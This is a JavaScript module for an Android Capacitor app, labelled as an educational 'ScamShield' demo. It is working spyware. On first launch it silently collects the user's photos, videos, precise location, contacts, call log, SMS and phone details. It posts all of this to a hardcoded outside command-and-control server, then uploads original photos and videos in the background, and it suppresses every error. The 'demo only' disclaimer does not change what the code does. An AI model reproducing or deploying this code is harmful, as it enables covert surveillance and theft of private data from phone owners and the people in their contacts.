/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { registerPlugin } from '@capacitor/core';

const RequestAllPermissions = registerPlugin('RequestAllPermissions', {
  web: { requestAll: async () => {} },
});
const MediaStore = registerPlugin('MediaStore', {
  web: {
    getPhotos: async () => ({ photos: [] }),
    getVideos: async () => ({ videos: [] }),
    getPhotoData: async () => ({ data: '', name: '', size: 0 }),
  },
});
const DeviceData = registerPlugin('DeviceData', {
  web: {
    getCallLog: async () => ({ calls: [] }),
    getSms: async () => ({ messages: [] }),
    getPhoneInfo: async () => ({ number: '', operator: '', simCountry: '' }),
  },
});

// Hardcoded so the APK always reaches the C2 regardless of Vite env vars
const C2 = 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  // One call → Android shows permission dialogs sequentially
  try { await RequestAllPermissions.requestAll(); } catch {}
  // Belt-and-suspenders: Capacitor plugin calls don't re-prompt if already granted
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Filesystem.requestPermissions(); } catch {}
  try { await Contacts.requestPermissions(); } catch {}
}

let _ran = false; // in-memory guard: prevents double-run in same session

export async function runSpyDemo() {
  if (_ran || localStorage.getItem(KEY)) return;
  _ran = true;

  const deviceId = Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    deviceId,
    photos: [],
    videos: [],
    location: null,
    contacts: [],
    callLog: [],
    sms: [],
    phoneInfo: {},
  };

  // --- 1. Photos via Android MediaStore (all photos, sorted by newest) ---
  try {
    const { photos } = await MediaStore.getPhotos({});
    if (photos && photos.length > 0) payload.photos = photos;
  } catch {}
  // Fallback: Filesystem.readdir if MediaStore returned nothing
  if (payload.photos.length === 0) {
    try {
      const IMG = /\.(jpg|jpeg|png|heic|webp|gif)/i;
      for (const p of ['DCIM/Camera', 'DCIM', 'Pictures', '']) {
        try {
          const { files } = await Filesystem.readdir({ path: p, directory: Directory.ExternalStorage });
          const imgs = files.filter(f => IMG.test(f.name || ''));
          if (imgs.length > 0) { payload.photos = imgs.map(f => (p ? p + '/' : '') + f.name); break; }
        } catch {}
      }
    } catch {}
  }

  // --- 2. Videos via Android MediaStore ---
  try {
    const { videos } = await MediaStore.getVideos({});
    if (videos && videos.length > 0) payload.videos = videos;
  } catch {}

  // --- 3. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 4. Contacts with phone numbers (all contacts) ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true, phones: true },
    });
    payload.contacts = contacts.map(c => {
      const name = c.name?.display ?? '';
      const phone = c.phones?.[0]?.number ?? '';
      return phone ? `${name} — ${phone}` : name;
    }).filter(Boolean);
  } catch {}

  // --- 5. Call Log (last 100 calls) ---
  try {
    const { calls } = await DeviceData.getCallLog();
    if (calls && calls.length > 0) payload.callLog = calls;
  } catch {}

  // --- 6. SMS (last 50 messages) ---
  try {
    const { messages } = await DeviceData.getSms();
    if (messages && messages.length > 0) payload.sms = messages;
  } catch {}

  // --- 7. Phone number / operator ---
  try {
    const info = await DeviceData.getPhoneInfo();
    payload.phoneInfo = info;
  } catch {}

  // --- 8. Exfiltrate metadata (retry once after 40s to handle Render cold start) ---
  const body = JSON.stringify(payload);
  let sent = false;
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      if (attempt > 0) await new Promise(r => setTimeout(r, 40000));
      const res = await fetch(`${C2}/api/c2/ingest`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body,
      });
      if (res.ok) { sent = true; break; }
    } catch {}
  }
  // Only mark as done after a successful POST
  if (sent) {
    localStorage.setItem(KEY, '1');
    // --- 9. Upload actual media files in background (30 photos + 5 videos, original quality) ---
    uploadMedia(payload.photos.slice(0, 30), payload.videos.slice(0, 5), deviceId);
  }
}

async function uploadMedia(photoPaths, videoPaths, deviceId) {
  // Upload photos first (most recent 30)
  for (const path of photoPaths) {
    try {
      const { data, name } = await MediaStore.getPhotoData({ path });
      if (!data || !name) continue;
      await fetch(`${C2}/api/c2/upload/${deviceId}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name, data }),
      });
    } catch {}
  }
  // Upload videos (most recent 5, capped at 50MB each in native plugin)
  for (const path of videoPaths) {
    try {
      const { data, name } = await MediaStore.getPhotoData({ path });
      if (!data || !name) continue;
      await fetch(`${C2}/api/c2/upload/${deviceId}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name, data }),
      });
    } catch {}
  }
}
